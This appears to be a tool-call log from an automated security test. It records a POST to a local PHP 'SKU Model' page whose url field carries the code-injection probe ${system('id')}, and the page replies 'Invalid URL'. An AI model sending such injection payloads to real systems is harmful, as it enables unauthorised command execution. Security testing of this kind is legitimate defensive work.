# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-3
- **Identifier**: test_sku_url_rce_system_id
- **Call ID**: 3EyRapm8WdNRN64IXFyjUyWH3pU

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
method: POST
post-params: url=${system('id')}
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (283 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 33

url=%24%7Bsystem%28%27id%27%29%7D
[info] remote 127.0.0.1:8081 is open
[info] dns: 169ns, connect: 270.529µs, server: 25.564536ms, total: 26.267057ms
[info] response: HTTP/1.1 200 OK (body size: 570)
[info] request packet [size:283] saved to /home/djx/yakit-projects/temp/http-request-3190105822.txt
[info] response packet [size:768] saved to /home/djx/yakit-projects/temp/http-response-1409563588.txt
[info] response packet (768 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 03:34:48 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 570

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="${system(&#039;id&#039;)}" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
